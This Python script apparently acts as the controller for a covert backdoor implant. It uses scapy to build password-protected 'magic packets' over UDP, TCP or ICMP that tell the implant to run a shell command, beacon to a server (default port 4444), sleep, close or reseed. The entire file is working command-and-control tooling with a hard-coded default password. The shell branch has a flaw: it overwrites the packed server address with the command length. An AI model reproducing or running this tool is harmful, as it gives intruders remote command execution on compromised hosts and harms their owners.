#!/usr/bin/env python3
import argparse
import socket
import struct
import sys

try:
    from scapy.all import (sendp, Ether, IP, IPv6, TCP, UDP, ICMP,
                           ICMPv6EchoRequest, Raw)
except ImportError:
    sys.exit("pip install scapy")

# COMMAND enum values (from your header)
CMD_SHELL = 0x010
CMD_CLOSE = 0x020
CMD_SLEEP = 0x030
CMD_ALIVE = 0x040
CMD_SYNCR = 0x060

CMD_MAP = {
    'shell': CMD_SHELL,
    'close': CMD_CLOSE,
    'sleep': CMD_SLEEP,
    'alive': CMD_ALIVE,
    'syncr': CMD_SYNCR,
}

ENUM_FMT = {1: '<B', 2: '<H', 4: '<I'}  # -fshort-enums일 때만 1/2

# unsigned long: LP64(Linux x86_64/aarch64)=8, LLP64(Windows)=4, ILP32=4
ULONG_FMT = {8: '<Q', 4: '<I'}

def build_payload(cmd, p1=0, p2=0, p3_port=0, p4=0, p5=0, p6=b'',
                  enum_size=4, password=b'', password_len=14,
                  max_cmd_len=1024, ulong_size=8):
    """
    Packed wire format (target: __attribute__((packed)), LP64 Linux):

        struct magic_packet {
            COMMAND         cmd;          // 4
            int             param_1;      // 4
            unsigned int    param_2;      // 4
            unsigned short  param_3;      // 2 (network order)
            unsigned long   param_4;      // 8 (LP64) / 4 (ILP32)
            uint32_t        param_5;      // 4
            char            param_6[MAX_CMD_LEN];
            char            password[14];
        } __attribute__((packed));
    """
    if len(p6) > max_cmd_len:
        raise ValueError(f"param_6 exceeds {max_cmd_len} bytes")
    if len(password) > password_len:
        raise ValueError(f"password exceeds {password_len} bytes")
    if ulong_size not in ULONG_FMT:
        raise ValueError("ulong_size must be 4 or 8")

    p6 = p6.ljust(max_cmd_len, b'\x00')
    pw = password.ljust(password_len, b'\x00')

    return (
        struct.pack(ENUM_FMT[enum_size], cmd) +        # cmd
        struct.pack('<i', p1) +                        # param_1 (signed)
        struct.pack('<I', p2) +                        # param_2
        struct.pack('>H', p3_port) +                   # param_3 (in_port_t, net order)
        struct.pack(ULONG_FMT[ulong_size],
                    p4 & ((1 << (ulong_size * 8)) - 1)) +  # param_4 (unsigned long)
        struct.pack('<I', p5 & 0xFFFFFFFF) +           # param_5 (uint32_t)
        p6 +                                           # param_6[MAX_CMD_LEN]
        pw                                             # password[14]
    )


def build_frame(proto, dst, payload, sport, dport):
    if proto == 'udp':    return Ether()/IP(dst=dst)/UDP(sport=sport, dport=dport)/Raw(load=payload)
    if proto == 'tcp':    return Ether()/IP(dst=dst)/TCP(sport=sport, dport=dport)/Raw(load=payload)
    if proto == 'icmp':   return Ether()/IP(dst=dst)/ICMP()/Raw(load=payload)
    if proto == 'udp6':   return Ether()/IPv6(dst=dst)/UDP(sport=sport, dport=dport)/Raw(load=payload)
    if proto == 'tcp6':   return Ether()/IPv6(dst=dst)/TCP(sport=sport, dport=dport)/Raw(load=payload)
    if proto == 'icmp6':  return Ether()/IPv6(dst=dst)/ICMPv6EchoRequest()/Raw(load=payload)
    raise ValueError(f"unknown proto: {proto}")

def main():
    ap = argparse.ArgumentParser(
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    ap.add_argument('cmd', choices=CMD_MAP.keys(), help='command to invoke')
    ap.add_argument('--proto', choices=['udp','tcp','icmp','udp6','tcp6','icmp6'],
                    default='udp')
    ap.add_argument('--dst',   default='127.0.0.1')
    ap.add_argument('--sport', type=int, default=1234)
    ap.add_argument('--dport', type=int, default=1234)
    ap.add_argument('--iface', default='lo')

    # command-specific
    g = ap.add_argument_group('per-command options')
    g.add_argument('--duration', type=int, default=60,    help='sleep: seconds')
    g.add_argument('--seed',     type=lambda s: int(s,0), default=0,
                   help='syncr: srand seed (supports 0x..)')
    g.add_argument('--server-ip',   default='127.0.0.1', help='alive: beacon target IP')
    g.add_argument('--server-port', type=int, default=4444, help='alive: beacon target UDP port')

    ap.add_argument('--enum-size', type=int, choices=[1,2,4], default=4,
                    help='sizeof(COMMAND); default 4 (GCC default). Set to 1/2 if built with -fshort-enums')
    ap.add_argument('--dry-run', action='store_true', help='print only, do not send')

    ap.add_argument('--password', type=str, default="justforfun", help="Beacon password")

    g.add_argument('--command', default='',
                   help='shell: command line (goes to param_6, length into param_4)')
    g.add_argument('--max-cmd-len', type=int, default=1024,
                   help='sizeof(param_6) in C++ (MAX_CMD_LEN)')
    g.add_argument('--ulong-size', type=int, choices=[4, 8], default=8,
                   help='sizeof(unsigned long): 8=LP64 Linux, 4=ILP32/LLP64')


    a = ap.parse_args()
    cmd = CMD_MAP[a.cmd]

    p1, p2, p3, p4, p5, p6 = 0, 0, 0, 0, 0, b''
    if a.cmd == 'sleep':
        p1 = a.duration
    elif a.cmd == 'syncr':
        p2 = a.seed & 0xFFFFFFFF
    elif a.cmd == 'alive':
        p3 = a.server_port
        # C++: in_addr_t server = static_cast<in_addr_t>(mp->param_4);
        # in_addr_t는 network-byte-order uint32 → big-endian으로 읽어 정수화
        p4 = struct.unpack('>I', socket.inet_aton(a.server_ip))[0]
    elif a.cmd == 'shell':
        p3 = a.server_port
        # C++: in_addr_t server = static_cast<in_addr_t>(mp->param_4);
        # in_addr_t는 network-byte-order uint32 → big-endian으로 읽어 정수화
        p4 = struct.unpack('>I', socket.inet_aton(a.server_ip))[0]
        p6 = a.command.encode('utf-8')
        # C++: size_t cmd_size = static_cast<size_t>(mp->param_4);
        p4 = len(p6) + 1        # NUL 포함 길이 (필요 없으면 +1 제거)


    pw_bytes = a.password.encode('utf-8')
    payload = build_payload(
        cmd, p1, p2, p3, p4, p5, p6,
        enum_size=a.enum_size,
        password=pw_bytes,
        max_cmd_len=a.max_cmd_len,
        ulong_size=a.ulong_size,
    )

    expected = (a.enum_size + 4 + 4 + 2
                + a.ulong_size + 4
                + a.max_cmd_len + 14)
    assert len(payload) == expected, (len(payload), expected)

    print(f"[+] payload len= {len(payload)}  head={payload[:32].hex()}")
    print(f"[+] password   = {a.password!r} ({len(pw_bytes)}B → 14B) @ offset {a.enum_size+4+4+2+a.ulong_size+4+a.max_cmd_len}")
    if a.cmd == 'shell':
        print(f"[+] command    = {a.command!r}  len(+NUL)={p4}")
    if a.cmd == 'alive':
        print(f"[+] beacon     -> {a.server_ip}:{a.server_port}/udp  p4=0x{p4:08x}")
    if a.cmd == 'sleep':
        print(f"[+] duration   = {a.duration}s")
    if a.cmd == 'syncr':
        print(f"[+] seed       = {a.seed:#x}")

    print(f"[+] payload len= {len(payload)}  head={payload[:24].hex()}")
    print(f"[+] password   = {a.password!r} ({len(pw_bytes)}B → 14B padded)")

    if a.dry_run:
        return

    pkt = build_frame(a.proto, a.dst, payload, a.sport, a.dport)
    sendp(pkt, iface=a.iface, verbose=False)
    print("[+] sent")

if __name__ == '__main__':
    main()